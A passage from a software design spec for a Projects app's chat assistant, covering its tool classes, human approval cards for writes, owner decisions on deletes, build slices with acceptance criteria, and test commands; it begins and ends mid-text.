`learning-resources/13-ag-ui-and-generative-ui.md` §4(e) is the worked
example. `apps/services/gateway/AGENTS.md` carries the second-consumer note
on `routes/projects/`.

---

## 5. The three guards

### 5.1 Authority — the route's, and only the route's

The tool never opens a database session and never holds SQL. It asks the
gateway, as the member. So every refusal the app already makes is the chat's
refusal too. The agent relays the refusal in plain words and does not try the
same write again.

- 404 for a row the member may not see (R5).
- 403 naming the permission the member lacks (`core.py:512-529`).
- 422 for a shape or privacy rule (`core.py:1258`, `:1318`).

The permissions that exist today, and the routes they guard, are the whole
authority model. The table in `project_management_app.md` §4 and the map in
`org_access_control.md` §8d.1 hold them. This spec adds **none**.

### 5.2 The tool class — the ceremony a write earns

| Class | Meaning | Card | Batch | `non_interactive_default` |
|---|---|---|---|---|
| **A** | Reads | None | — | — |
| **B** | A write the app can undo | One card, may list many rows | Yes | `"deny"` |
| **C** | A write that is hard to undo | One card per act, with counts | **No** | `"deny"` |
| **X** | Excluded from the chat | — | — | — |

`manifest.py` assigns the class. `@annotate` from
`acb_skills.tool_annotations` carries it to the permission layer, which defers
to the card (`permission_policy.py:197`). Annotation is not enforcement. The
tool awaits the card itself, and the fence in §12 asserts both.

No class B or C tool passes `non_interactive_default="approve"`. A test asserts
the absence structurally, the way `test_crm_agent_write.py` does.

### 5.3 Consent — the card

`request_confirmation(title, detail, context)` at the top of every class B and
C tool, before any mutating request is built. The `context` block is budgeted
under 4000 characters with the warning line first (WS-26d-write, "the card
stopped matching the wire"). A class C card starts with the counts.

### 5.4 D-PM-35 — the chat cannot hard-delete until WS-40 answers who may

⚠️ **SUPERSEDED.** The owner lifted this on 2026-10-22: `delete_project` and
`delete_task` are class C, one act per card (#1223, in production). On
2026-10-23 the owner extended the rule: every act of the Projects app is
reachable from the chat, behind a card where it destroys or reaches a person.
`one_projects_app.md` §5a (D-OP-9) holds that rule and slice OP-6. The text
below is the record of 2026-09-29.

**Decision (owner, 2026-09-29).** `delete_project` and `delete_task` are
class X. The chat's remove verb is archive. The agent proposed this rule, and
the owner accepted it on 2026-09-29 (§12, question 1).

**Why.** H-121 measured that no Projects route carries a permission check, and
that `DELETE /projects/nodes/{id}` cascades over a subtree on read visibility
alone. The owner deferred the fix as WS-40 and asked for a record. A chat tool
over that route would put the cascade one sentence away from any reader, with
a card as the only brake. A card guards against a mistake. It is not
authority, and §8d.3 says it must never be described as authority.

**What changes when WS-40 lands.** The two routes gain a permission. The two
tools move from class X to class C in `manifest.py`, and their cards carry the
counts the route already reads. Nothing else changes.

**The interim the owner declined (2026-09-29).** The option was to gate the
two tools on `projects:settings:write`, the one permission Projects already
has. The owner did not take it. That permission means "may edit the
vocabulary", and to use it for delete is the near-miss §8d.1 warns about.
Until WS-40, a person deletes in the app.

**Superseded in part (owner, 2026-10-22).** The owner asked for delete from the
chat, and the chat now has `delete_project` and `delete_task`. Both are class C.
Each act shows one approval card that leads with the counts, and no argument
skips the card. A delete has no undo, and the card says so. The tool text offers
archive first. This does not close H-121: the routes still check read visibility
only, so the card remains the one brake. WS-40 adds the permission later. The
bulk `delete` action stays refused. Fence: `test_projects_chat_coverage.py`
(`test_the_two_hard_deletes_are_guarded_tools`).

---

## 6. Data and attribution

**No new table, and no new column in slice 1.** Every write lands through a
route that already records a `pm_activities` row with `created_by` set from
the authenticated context (`core.py:2585`, R3). A chat write is attributed to
the member, because the member approved it.

**D-PM-36 — a chat write says it came from the chat. Built in S2.** The
skill sends one request header, `X-Actor-Via: chat:projects-assistant`. A
router-level dependency (`core.py::capture_actor_via`) binds it for the
request, and `record_activity` copies it into `meta.via`. `created_by` stays
the member, so authorship rules such as comment edit (`activities.py:306`)
keep working.

The timeline can then show "by Priya, through the assistant". A member who
reverts an assistant edit can see which ones those were. One seam, one
field. A header outside the pattern binds nothing, so the human path is
unchanged. The fences are `tests/unit/test_projects_actor_via.py` (the
dict, the dependency and the router) and `tests/live/live_actor_via.py`,
which reads the JSONB back from a real Postgres (R8).

---

## 7. Keeping pace — the chat follows the app by a fence

The owner's second directive is the hard one. The app gains features every
week, and a chat that lists its abilities in prose is stale by the next merge.
The Tasks persona proved that: it sent members to a "Connect workspace" button
for two weeks after the button was deleted (`taskAssistantPersona.ts:33-40`).

### 7.1 D-PM-37 — every Projects route is mapped or excluded, and a test says so

`manifest.py` is a table. One row per route template, in the shape the router
reports it: method, path, tool name, class. A row may instead say `excluded`
and carry a reason. `tests/unit/test_projects_chat_coverage.py` does three
things.

1. It imports `gateway.routes.projects.router` and walks `router.routes`.
2. It fails on any route that has no manifest row. The message names the
   route and says: map it to a tool, or exclude it with a reason.
3. It fails on any manifest row that names a route the router no longer
   serves. A stale tool is a lie the agent will tell.

So a pull request that adds a Projects endpoint fails CI until its author
decides what the chat does with it. The decision costs one line. The fence
is R7's answer to "continuously update".

**Extended by D91, decided 2026-10-06.** `projects_agent_parity.md` §6
takes this rule from the route to the request field and to the UI client
method. That spec owns the extension.

### 7.2 The persona and the instructions come from code

The agent's instruction file names workflows and rules. It does not list
tools. The executor already injects the tool docstrings, and the tools come
from the manifest, so the list the model sees is the list that runs. A tool's
docstring is the one place its behaviour is described, and it is beside the
code that does it.

### 7.3 The card file never blocks a ship

§4.2's generic card renders any unknown tool from its class. So a new tool
reaches the member with a correct card on the day it merges. A bespoke card
is a later polish, not a gate.

### 7.4 What still needs a person

A new **workflow** (§3.4) needs a paragraph in `instructions.md`. A new
**guarded act** needs its counts on the card, and a reviewer must check that
the route reads those counts before it writes. The fence catches the route.
It cannot judge the card.

---

## 8. Cost

The agent declares `tier-balanced` as its default (D-AI-4). The rail passes the
member's chat model through `AgentChat model=… lockModel`, and a Projects
settings entry for it follows the Tasks shape (`TaskSettingsModal.tsx:40-77`)
in slice 5. Every completion passes the gateway's `/v1` chokepoint
(`orchestrator/agents.py:412-438`), so local metering and the Router hop both
apply without a change here. ⚠️ `ROUTER_SERVING_ENABLED` is off, and H-42 says
the rate card is unpriced. So the chat spends no credits today, and a customer
sees no AI usage for it. This spec does not change that.

**The owner kept `tier-balanced` on 2026-09-29** (§12, question 3). The
default is `PROJECTS_AGENT_MODEL` in `apps/agents/agent-projects/agents.py`.
Review the default again after H-42 prices the rate card.

---

## 9. Decisions

- **D-PM-35** — the chat cannot hard-delete until WS-40 answers who may. §5.4.
- **D-PM-36** — a chat write carries `meta.via` on its activity row. §6.
- **D-PM-37** — every Projects route is mapped or excluded in
  `manifest.py`, and `test_projects_chat_coverage.py` fails otherwise. §7.1.
- **D-PM-39** — only the server creates an agent row or a system row. A
  LiteLLM reply and a compaction summary stay in the browser until a later
  slice gives them a server writer. §20.5.
- **D-PM-40** — ⚠️ SUPERSEDED 2026-10-23 by D-OP-9 (`one_projects_app.md` §5a): grants move to class C behind a card in OP-6. Record: the chat does not write grants. The two grant writes in
  `manifest.py` stay class X. The chat may propose a grant in words, and a
  person applies it in the app. §12, question 2.

D-PM-36 and D-PM-37 are agent-proposed. The owner may overrule either of
them. The owner decided D-PM-39 on 2026-09-28, with the option "Accept it
now, fix later". The owner accepted D-PM-35 and decided D-PM-40 on
2026-09-29, in chat, when the owner took the agent's recommendations.

---

## 10. Slices

Each slice is one pull request. Each one is useful alone.

| Slice | Builds | Gate |
|---|---|---|
| **S1 · Read** — ✅ **BUILT 2026-09-22** | `skill-projects` class A tools · `manifest.py` with every route classified · the coverage fence · `agent-projects` registered · the rail behind the flag · the persona · `TaskListCard` and a titled card for every other read | AGENT-SAFE |
| **S2 · Write** — ✅ **BUILT 2026-09-22** | The fifteen daily class B tools with the card (create, update, assign, comment, subtasks, link, unlink, move, watch, complete, defer, restore a task, create and update a project, save a report) · `ActionResultCard` · `X-Actor-Via` and `meta.via` (D-PM-36) | AGENT-SAFE |
| **S2b · The rest of class B** — ✅ **BUILT 2026-09-23** | The vocabulary writes (status, type, field, tag create and update) · edit a comment · recurrence · the personal task and overlay · the two reads they need (`recurrence`, `my_task`) · the agent instructions now describe the writes (S2 left them saying "reads only") | AGENT-SAFE |
| **S3 · Guarded** — ✅ **BUILT 2026-09-23** | The seventeen class C tools in `guarded.py` with impact-first cards · the one-act-one-card rule and its test · the agent instructions name the guarded acts | AGENT-SAFE |
| **S4 · Workflows** — ✅ **BUILT 2026-09-23** | W1 plan (`propose_plan` over a `planCard`), W2 status report (`status_report`), W3 weekly (`render_report`), W4 stuck and W5 triage (instructions over the tools) · five templates in the shared catalog (`timeline`, `taskBoard`, `dataGrid`, `reportCard`, `planCard`) with a lockstep fence · `edit_task` and `edit_project` over a `formCard` · the board reloads after a chat write (`cc-projects-changed`) · the chat model setting reused | AGENT-SAFE |
| **S5 · The rest** — ✅ **BUILT 2026-09-23** | The eleven reads and writes that were still in `PLANNED` (`inbox.py`: views, calendar, contexts, watchers, intake, notifications, grants). `PLANNED` is empty of WS-27bm names: every `/projects` route is built or excluded by name | AGENT-SAFE |
| **S6 · Navigation** — ✅ **BUILT 2026-09-23** | The frontend-tool dispatcher (`acb_skills.frontend_tools`, `runFrontendToolEvent`) · `open_in_app` and the page's three handlers · the two S2 follow-ups (an unknown address named on the card, the subtasks receipt opens the parent) | AGENT-SAFE |
| **Visual review** — ✅ **DONE 2026-09-23** | The rail and the cards seen in eight contexts. The defects it found are fixed (§4.2) | AGENT-SAFE |
| **S7a · Capacity** — ✅ **BUILT 2026-09-23** | `GET /projects/analytics/capacity` · the Analytics app's Capacity panel · the report section `capacity` · the chat tool `team_capacity` (§13.3) | AGENT-SAFE |
| **S7b · Fit** — ✅ **BUILT 2026-09-24** | `GET /projects/tasks/{id}/candidates` and its draft form · `GET /projects/analytics/rebalance` · "Suggested" in the assignee picker · the chat tools `fit_for_task` and `rebalance` (§13.4) | AGENT-SAFE |
| **S7c · Conflicts** — ✅ **BUILT 2026-09-24** | `GET /projects/analytics/conflicts` with seven kinds · the Conflicts panel · the report section `conflicts` · the chat tool `find_conflicts` · the dependency rule moved to the server with one fixture for both sides (§13.5, §10.5) | AGENT-SAFE |
| **S7d · Plan with capacity** — ✅ **BUILT 2026-09-24** | `propose_plan` gains start dates and dependencies, and shows each owner's fit and hours across the plan on the card, through `POST /projects/plan/preview` (§13.6, §10.6). No phases | AGENT-SAFE |
| **S8 · Documents and downloads** — ✅ **BUILT 2026-09-24** | A written document opens beside the board, as in `/chat` · the panel follows the session · Download PDF for a Markdown or HTML file · Download and Download PDF for a saved report, in the Reports app and on the chat's report card · the Files section of the instructions (§14) | AGENT-SAFE |
| **S9 · Entity pills** — ✅ **BUILT 2026-09-24** | A task, a project, a person, a status and a tag in a chat answer draw as a pill. A task or a project opens in this tab. A pill links only on exactly one match in the same message's tool results. The link colour, the made-up stat delta, the missing space before bold and the date that wrapped (§15) | AGENT-SAFE |
| **S7e · On-the-fly analysis** — ✅ **BUILT 2026-09-24** | `GET /projects/analytics/dataset` and the read tool `task_dataset`: a capped table, or the server's groups over the full set. The rule for numbers the chat computes itself (§13.7, §10.7) | AGENT-SAFE |
| **S10 · Chat follow-ups** — ✅ **BUILT 2026-09-25** | The checkpoint names its agent · the plan card edits after · a lost project write gives a receipt · the Throughput pin, if S7e is on main (§16) | AGENT-SAFE |
| **S11 · Outlook schedules** — ✅ **BUILT 2026-09-26** | The outlook's capacity reads each person's schedule. Absences apply only for an admin viewer. The report section passes the reader's grant. The panel says when it does not count leave (§17) | AGENT-SAFE |
| **S12 · Follow-ups** — ✅ **BUILT 2026-09-28** | The end-date count follows the grant (H-188) · one broken panel does not blank Analytics · an @name turn keeps the agent that ran (§18) | AGENT-SAFE |
| **S13 · Message integrity** — ✅ **BUILT 2026-09-28** | Only the run changes an agent reply, and the fold seals it · no client updates a system row · a declined write names its ids in unchanged · one migration, run_member_email and run_final_at (§19) | AGENT-SAFE |
| **S14 · No forged agent rows** — ✅ **BUILT 2026-09-28** | The server mints the agent row of a run when the run starts · no client inserts an agent row or a system row · an empty minted row stays hidden · a creator owns only a room with no rows, and migration 221 backfills every creator's owner row (§20) | AGENT-SAFE. D-PM-39 decided by the owner 2026-09-28 |
| **S15 · Chat is saved on production** — ✅ **BUILT 2026-09-29** | A JSON body to the gateway names its content type, so a save gets no 422 · each chat, room, fold, mint, run-trace and blob write binds the tenant · `_load_room` binds it too, so no member owns a room that they cannot see · an empty server answer keeps the browser cache · an R8 suite, a smoke check and an alarm (§21) | AGENT-SAFE. A live defect, audited by the diagnosis of 2026-09-29 |
| **H-229 · Chat attachments** — ✅ **BUILT 2026-10-04** | `read_attachment` reads the text of a `.docx`, PDF, `.txt`, `.md` or `.csv` file attached in this chat, by pure parsing · an upload to a shared agent lands in its thread's own folder · an older flat upload reads only in the thread that the blob history names (§22) | AGENT-SAFE. Restores the flow that D85 stopped |
| **CIV-SMOKE-TURN · The smoke runs a real turn** — ✅ **BUILT 2026-11-27, on since 2026-11-29** (tasks 4061, 6936) | The release smoke runs one short model turn with tools on, in the smoke org. The stream ends with `done`, the saved answer has text, and no gateway line of the turn holds a Traceback (red with `LOG_FORMAT=json` only, and a warning today). `SMOKE_CHAT_TURN` and `SMOKE_CHAT_TURN_CAP_USD` in the box `.env`. Two cap guards: the smoke's own count of turns, and the metered spend. `deploy/smoke_chat.sh --turn-only` (§21.10) | HIGH: the deploy path. The owner sets the cap before the switch goes on |
| **Flip** | `NEXT_PUBLIC_PROJECTS_CHAT` on the box | `enforcement-flip`, granted until 2026-11-30 (`.claude/OWNER_GRANTS.md`, PR #487) |
| **Delete** | `delete_project`, `delete_task` from class X to C | Blocked on WS-40 |

### 10.1 Acceptance — S1

**Done when:**
1. `agent_registry.json` lists `projects-assistant`, and `GET /agent/list`
   returns it for a member with `feature:projects`.
2. Every class A tool calls the gateway with `X-User-Email` from the run
   ContextVar. A run with no user makes zero HTTP calls.
3. `manifest.py` classifies every route `router.routes` reports, and
   `test_projects_chat_coverage.py` passes. Removing one row makes it fail.
4. The rail renders in the `ai-chat` slot when the flag is on. The slot stays
   `preview` when it is off. `projectApps.test.ts` covers both.
5. "What is stuck in Marketing?" in the rail returns the server's numbers,
   and the card opens the Analytics app. Since R5f of `projects_reports.md`,
   the card opens the Reports app.

**Tests:** `tests/unit/test_projects_chat_coverage.py` ·
`tests/unit/test_projects_agent.py` (the recording fake client, copied from
`tests/unit/_crm_agent_fakes.py`) · `src/app/projects/lib/projectApps.test.ts`
· `src/app/projects/lib/assistantPersona.test.ts`.

### 10.2 Acceptance — S2 and S3

**Done when:**
1. Every class B and C tool awaits `request_confirmation` before any mutating
   request is built. A denied card makes zero mutating calls, and every call
   before the card is a `GET` or a preview the manifest records as writing
   nothing (`READ_ONLY_POSTS`, D-PM-29).
2. No class B or C tool passes `non_interactive_default="approve"`. The test
   asserts the absence in the source.
3. A class C tool given a list refuses before the card.
4. The class C card's first line carries the counts the route reads.
5. A write with `X-Actor-Via` lands `meta.via` on its activity row, against a
   real database (R8).

### 10.3 Acceptance — S7a

**Done when:**
1. The route returns one row for each assignee of open work in scope, and one
   Unassigned row. For the same scope, `open_tasks` on each row equals the
   Load route's count for that person. An R8 test proves this on a real
   database.
2. For a caller without `admin:members:read`, the response says
   `hr_visible: false`. It has no hours, absence, `end_date`,
   `max_concurrent_tasks` or at-risk keys. A test proves the keys are absent,
   not null.
3. If no open task on a row has an estimate, the row has no spare or committed
   hours, and it says why.
4. `horizon_days` changes the window. The default is 14, and the route
   refuses a value outside 1 to 90. The response prints both windows.
5. The at-risk list and the pill equal `workload.at_risk_tasks` and
   `workload.classify` for the same inputs. The People dashboard reads the
   same leaf module, and its tests still pass.
6. `capacity` is in `SECTIONS`, `_REPORT_SECTIONS`, `RenderedBody` and
   `reportEmail.ts`. One lockstep test fails when one of the four lacks it.
   `capacity` is not in `_DEFAULTS`.
7. `team_capacity` is class A and in `manifest.py`, and the coverage fence
   passes. A run with no user makes zero HTTP calls.
8. The panel draws from the route only, and counts nothing in the browser.
   Somebody looks at it in light mode, at compact density, under a changed
   accent, and beside Load.

### 10.4 Acceptance — S7b

**Done when:**
1. `GET /projects/tasks/{id}/candidates` returns at most 3 candidates, ranked
   by `rank_candidates` and by no second ranker. A source test asserts that
   the new modules import `rank_candidates` and do not call `score_skills`.
2. The match text is the title, the tag names and the capped description. A
   test shows that a skill named only in a tag ranks a person.
3. The pool follows §13.4 rule 4. A test shows a person with no open task as a
   candidate, and no assignee or agent in the list.
4. The window follows §13.4 rule 4, and the response prints it.
5. With no estimate for any candidate, every rank follows §13.4 rule 2. A
   test with a mixed list proves that `spare_hours` is absent on EVERY
   candidate, not zero, and `test_people_suggestions.py` passes unchanged.
6. Each of the three warnings in §13.4 rule 5 has its own test.
7. A caller without `admin:members:read` gets 200 with `hr_visible: false` and
   no `candidates` key. A test proves that the key is absent.
8. `GET /projects/candidates?title=&tags=&due=` returns the same body as the
   task route for the same text and due date. The test uses a task with no
   assignees, because the task route leaves its assignees out. A title shorter than 2
   characters gets 422.
9. `GET /projects/analytics/rebalance?project_id=&include_subtree=&horizon_days=`
   lists the at-risk tasks in scope with their helpers, and the idle people
   with the unassigned tasks in scope. The helpers and the idle people come
   from the rule 4 pool, so an idle person with no work in scope appears.
   Both suggester routes call the one leaf join. An R8 test proves that no task outside the viewer's grant
   appears. A caller without the grant gets no `at_risk` and no `pickups` key.
10. "Suggested" renders above the name search in `TaskBody` only, and hides
    when `hr_visible` is false. A pick goes through the existing `onPick`,
    which writes `PUT /projects/tasks/{id}/assignees`. A pure lib function
    holds the decisions, and a vitest covers it.
11. `fit_for_task` and `rebalance` are class A, and `manifest.py` maps the
    three routes. The coverage fence passes. A run with no user makes zero
    HTTP calls, and no tool sends a request that is not a GET.
12. The status header, the §10 row, the board row and the INDEX line say that
    S7b is built (R4).

### 10.5 Acceptance — S7c

**Done when:**
1. One fixture file drives both `dependency_conflict` (pytest) and
   `conflicts()` (vitest). If one case changes, both suites fail.
2. The route returns only the seven kinds. An R8 test builds each kind once
   on a real database.
3. A `blocks` link whose blocker the viewer cannot see gives no row. An R8
   test proves that the blocker's id and title are absent from the body.
4. A `relates_to` or `duplicates` link never gives a row. A closed blocker
   never gives `dependency_order` or `blocker_late`. A pair that is late and
   misordered gives one `blocker_late` row and no `dependency_order` row.
5. A blocker in a stopped project still gives a row. An R8 test proves it.
6. Without the HR grant, the body says `hr_visible: false` and carries none of
   the four HR kinds. A test proves that they are absent.
7. `absent_on_due`, `leaving` and `over_concurrency` agree with
   `candidate_warnings` for the same inputs, and `test_projects_candidates.py`
   passes unchanged.
8. The `overcommitted` rows equal `at_risk_tasks` for the same person and
   inputs, filtered to the scope.
9. `parallel_person` follows rule 6. Tests show no row for two tasks, for
   three tasks in one top-level project, for tasks whose spans share no day,
   or for a task with one date. Three tasks that are due today give a row. In a project scope, a person with one in-scope task and two
   visible tasks in other top-level projects on the same day gives one row. A
   test proves the cap of 5.
10. `horizon_days` outside 1 to 90 gets 422, and the response prints its
    window.
11. `conflicts` is in `SECTIONS` and not in `DEFAULT_SECTIONS`. The lockstep
    test passes, and a new opt-in test fails if `conflicts` enters the
    defaults.
12. `find_conflicts` is class A and in `manifest.py`, and the coverage fence
    passes. A run with no user makes zero HTTP calls.
13. The panel draws from the route only, and a lib test scans it for
    arithmetic. Somebody looks at it in light mode, at compact density, under
    a changed accent, and beside Capacity.
14. The status header, the §10 row, the board row and the INDEX line say that
    S7c is built (R4).

### 10.6 Acceptance — S7d

**Done when:**
1. `propose_plan` accepts `key`, `start` and `after`. It refuses each rule 7
   case before any card, and a test proves each case makes zero calls that are
   not GET.
2. A recording fake shows the rule 8 order, exactly one `_confirm`, and no
   call that is not GET outside the routes the manifest gives the tool.
3. Every link is on the confirm card. A card over the limit refuses.
4. When the fake refuses the fifth `POST /projects/tasks`, the receipt lists
   the created ids, names the failed row and counts the rows not tried. No
   delete or archive call runs.
5. Every `due_at` and `start_date` that the tool posts equals the submitted
   value, also for a pair that conflicts. The card carries the warning
   sentence (rule 3).
6. The preview route. Without the HR grant, the body says `hr_visible: false`
   and carries no fit or hours keys, and a test proves they are absent. With
   the grant, an owner with no skill match shows "no match", not an absent
   fit. Two plan rows for one owner mark the second when the hours run out.
   An R8 test shows that the hours equal `person_capacity` plus the plan rows,
   and that work outside the viewer's grant has no effect.
7. A source test asserts that the preview imports `dependency_conflict` and
   `rank_candidates`, and never calls `score_skills`.
8. A vitest over a pure lib function for the PlanCard: the submit carries
   `start`, `after` and the three scores, the fit and the hours are read-only,
   and a marked row shows its mark.
9. MANIFEST, `READ_ONLY_POSTS` and COMPOSITE (with `link_tasks` added) are
   updated, and `test_projects_chat_coverage.py` passes.
10. `instructions.md` W1 no longer asks for phases, and a test fails if the
    word comes back into W1.
11. The status header, the §10 row, the board row and the INDEX line say that
    S7d is built (R4).

### 10.7 Acceptance — S7e

Each item maps to the §13.7 rule with the same number.

**Done when:**
1. `GET /projects/analytics/dataset` lives in `analytics_dataset.py` and
   writes nothing. `task_dataset` is class A in `reads.py`, and it issues only
   that GET. `instructions.md` forbids `write_artifact`, `run_script` and
   `code_task` over the rows, and a test pins the sentence. The spec calls
   the fence advisory.
2. `state=open` uses `load_open_where` and `load_params`, and `closed` and
   `all` use Throughput's scope with `archived_at IS NULL`. An R8 test shows
   that the open total equals the `analytics/load` total for one scope. An
   unreadable project gives 404, and a hidden project's tasks are absent from
   the portfolio.
3. A source test asserts that the module imports `cycle_cte_sql` and has no
   `completed_at` subtraction. An R8 test shows that the median and the p90
   equal Throughput's figures for the same tasks.
4. An unknown column gives 422. `columns=` returns only the named columns, and
   the full set carries the tag names and the status names.
5. An R8 test proves that the id and the title of a hidden blocker are absent
   from the body, and that a visible blocker is present.
6. The default limit is 200. A limit above 500 or below 1 gives 422. An R8
   test shows `total`, `truncated` and the stable order at the cap.
7. An unknown `group_by`, an unknown `measure` or an unknown filter key gives
   422. R8 tests check the group values against hand-computed figures, the
   median and the p90 over the full set, and the HR gate. Without the grant,
   the value keys are absent for `assignee` with `estimate_sum` or a cycle
   measure. An agent group carries `agent: true`. Without the grant, no row
   has a `cycle_hours` or an `estimate_mins` key, also for `full_id,cycle_hours`
   alone, and `hidden_columns` names them. With the grant, every column comes
   back. Without the grant, a tag that only one person uses hides its value
   and keeps `n`. A group of 3 people shows its value, and the HR viewer
   sees every value. Mutations that restore the per-request rule, set K to 1
   or drop the K rule each fail an R8 test.
8. The tool trailer tells the model not to compute a figure over the whole
   set when `truncated=yes`. `instructions.md` carries the two labels, and a
   test pins them.
9. The three old sentences are gone from `instructions.md`, and tests pin the
   new ones. The S9 tests still pass.
10. Hermetic tests pin the header line, the pipe cells, the 80-character cut,
    the fence and the trailer, in both modes.
11. `__all__`, `own_tool_scope` and MANIFEST carry `task_dataset`. The
    `agents.py` description names capabilities, not tools. So it names the
    capability ("a table of tasks or the server's exact groups over them")
    and not the tool name (corrected in S10, §16).
    `test_projects_chat_coverage.py` and `test_projects_agent.py` pass.
12. The status header, the §10 row, the board row and the INDEX line say that
    S7e is built (R4).
13. Amended 2026-09-28 (`projects_reports.md` §9, Q10). The groups by
    assignee follow §7.1 of `projects_reports.md`. R5d of that spec holds
    the rules and the tests.

---

## 11. Verification

Run from the repo root, with a database up. R8: with no database, 843 tests
skip and the run still reads green.

```
bash scripts/dev_db.sh
eval "$(bash scripts/dev_db.sh --export)"
uv run pytest tests/unit/test_projects_chat_coverage.py tests/unit/test_projects_agent.py
uv run pytest tests/unit/test_tenant_coverage.py
uv run python tests/live/live_actor_via.py   # D-PM-36 on a real row
```

For S7a, with `TENANT_LADDER_DATABASE_URL` set, because the R8 tests skip
without it and the run still reads green:

```
uv run pytest tests/unit/test_projects_analytics_capacity.py tests/unit/test_people_dashboard.py tests/unit/test_projects_chat_coverage.py tests/unit/test_projects_agent.py tests/unit/test_projects_reports.py tests/unit/test_projects_report_sections_lockstep.py tests/unit/test_projects_reportable_reports.py
```

For S7b, with the same database settings:

```
uv run pytest tests/unit/test_projects_candidates.py tests/unit/test_projects_analytics_rebalance.py tests/unit/test_people_suggestions.py tests/unit/test_people_dashboard.py tests/unit/test_projects_assignees.py tests/unit/test_projects_analytics_capacity.py tests/unit/test_projects_routes.py tests/unit/test_projects_chat_coverage.py tests/unit/test_projects_agent.py
```

In `workbench/control_plane`, run `npx tsc --noEmit` and
`npx vitest run src/app/projects/lib/assignees.test.ts src/app/projects/lib/candidates.test.ts`.
Then look at the task panel's picker in light mode, at compact density, under
a changed accent, and beside the bulk bar's picker. The slice creates the two
new pytest files and `candidates.test.ts`.

For S7c, with the same database settings:

```
uv run pytest tests/unit/test_projects_analytics_conflicts.py tests/unit/test_projects_candidates.py tests/unit/test_projects_analytics_capacity.py tests/unit/test_projects_relations.py tests/unit/test_projects_report_sections_lockstep.py tests/unit/test_projects_reports.py tests/unit/test_projects_chat_coverage.py tests/unit/test_projects_agent.py
```

In `workbench/control_plane`, run `npx tsc --noEmit` and
`npx vitest run src/app/projects/lib/timeline.test.ts src/app/projects/components/TimelineView.test.ts src/app/projects/lib/conflicts.test.ts src/lib/reportEmail.test.ts`.
The timeline's copy of the rule must not change. The slice creates `test_projects_analytics_conflicts.py`, `gateway/conflicts.py`,
`lib/conflicts.ts`, `lib/conflicts.test.ts` and the fixture file.

For S7d, with the same database settings:

```
uv run pytest tests/unit/test_projects_agent_writes.py tests/unit/test_projects_agent.py tests/unit/test_projects_chat_coverage.py tests/unit/test_projects_candidates.py tests/unit/test_projects_analytics_capacity.py tests/unit/test_projects_analytics_conflicts.py tests/unit/test_projects_relations.py tests/unit/test_projects_plan_preview.py
```

In `workbench/control_plane`, run `npx tsc --noEmit` and
`npx vitest run src/components/genUITemplates.test.ts src/app/projects/lib/planCard.test.ts`.
Then look at the plan card in light mode, at compact density, under a changed
accent, and beside the board. The slice creates `test_projects_plan_preview.py`
and `planCard.test.ts`.

For S8, with the same database settings:

```
uv run pytest tests/unit/test_pdf_render.py tests/unit/test_documents_pdf_route.py tests/unit/test_projects_chat_coverage.py tests/unit/test_projects_agent.py tests/unit/test_genui_catalog_lockstep.py tests/unit/test_projects_reports.py tests/unit/test_projects_report_sections_lockstep.py tests/unit/test_projects_reportable_reports.py
```

In `workbench/control_plane`, run `npx tsc --noEmit` and
`npx vitest run src/lib/autoOpenArtifact.test.ts src/lib/artifactKind.test.ts src/lib/reportEmail.test.ts src/app/projects/lib/reportFiles.test.ts src/app/api/documents/pdf/pdf.test.ts`.
Then look at the report card in the rail, and at the Reports app, in light
mode, at compact density and under a changed accent. The slice creates the
two pytest files, the three new vitest files, `gateway/pdf_render.py`,
`routes/documents.py` and `lib/autoOpenArtifact.ts`.

For S9, with the same database settings:

```
uv run pytest tests/unit/test_projects_agent.py tests/unit/test_projects_chat_coverage.py tests/unit/test_genui_catalog_lockstep.py tests/unit/test_projects_agent_writes.py
```

In `workbench/control_plane`, run `npx tsc --noEmit` and
`npx vitest run src/lib/remarkEntityPills.test.ts src/lib/entityIndex.test.ts src/components/ui/EntityPill.test.ts src/components/markdownPills.test.ts src/components/genUITemplates.test.ts src/lib/theme/`.
Then look at an answer with pills in the rail and in `/chat`. Look in light
mode, at compact density, under a changed accent and at 390px. The slice
creates the four new vitest files, `lib/remarkEntityPills.ts`,
`lib/entityIndex.ts`, `lib/projectToolRows.ts`, `ui/EntityPill.tsx` and
`ChatEntityPill.tsx`.

For S7e, with `TENANT_LADDER_DATABASE_URL` set:

```
uv run pytest tests/unit/test_projects_analytics_dataset.py tests/unit/test_projects_chat_coverage.py tests/unit/test_projects_agent.py tests/unit/test_projects_agent_writes.py
```

S7e changes no frontend file, so it has no vitest command. If a later change
touches the chart templates, run `npx tsc --noEmit` and
`npx vitest run src/components/genUITemplates.test.ts` in
`workbench/control_plane`. The slice creates
`routes/projects/analytics_dataset.py` and
`tests/unit/test_projects_analytics_dataset.py`. The tool lives in
`reads.py`.

For S10, with `DATABASE_URL` and `TENANT_LADDER_DATABASE_URL` set to the
same tenant database. `test_rooms.py` reads `DATABASE_URL`, and its R8 tests
skip without it:

```
uv run pytest tests/unit/test_projects_agent_writes.py tests/unit/test_projects_agent.py tests/unit/test_projects_chat_coverage.py tests/unit/test_genui_catalog_lockstep.py tests/unit/test_projects_plan_preview.py tests/unit/test_rooms.py tests/unit/test_chat_hardening.py tests/unit/test_projects_analytics_throughput.py
uv run ruff check apps/skills/skill-projects/skill_projects/forms.py
```

In `workbench/control_plane`, run `npx tsc --noEmit` and
`npx vitest run src/lib/assistantCheckpoint.test.ts src/app/projects/lib/planCard.test.ts src/components/genUITemplates.test.ts src/components/entityPillsAuthor.test.ts src/components/entityPillsGate.test.ts src/lib/theme/`.
Then look at the "Waits on" control on the plan card in light mode, at
compact density, under a changed accent, and beside the board. The slice
creates `lib/assistantCheckpoint.ts` and `lib/assistantCheckpoint.test.ts`.

`test_projects_report_sections_lockstep.py` is the lockstep test of §10.3
item 6. It is a pytest that reads the two TypeScript files as text, so one test
covers the Python and the TypeScript halves.

In `workbench/control_plane`:

```
npx tsc --noEmit
npx vitest run src/app/projects/lib/projectApps.test.ts src/app/projects/lib/assistantPersona.test.ts
npx vitest run src/app/projects/lib/capacity.test.ts src/lib/reportEmail.test.ts src/app/projects/lib/analyticsRead.test.ts
```

`capacity.test.ts` is the Capacity panel's own test. The panel cannot render
in this node-env suite, so its decisions live in `lib/capacity.ts`. The test
also scans the panel and that module for arithmetic (§10.3 item 8).

Then the check no test makes (`DESIGN_SYSTEM.md` §8). Look at the rail in
light mode, at compact density, under a changed accent, and beside the board.

---

## 12. Questions for the owner — answered 2026-09-29

The owner answered all three in chat on 2026-09-29, and took the agent's
recommendation each time. The manifest already matched each answer, so no
tool changed class.

1. **Delete.** Accept D-PM-35, or take the interim gate on
   `projects:settings:write`. §5.4 gives the case against the interim.

   **Answer (owner, 2026-09-29).** Accept D-PM-35. Hard delete stays off the
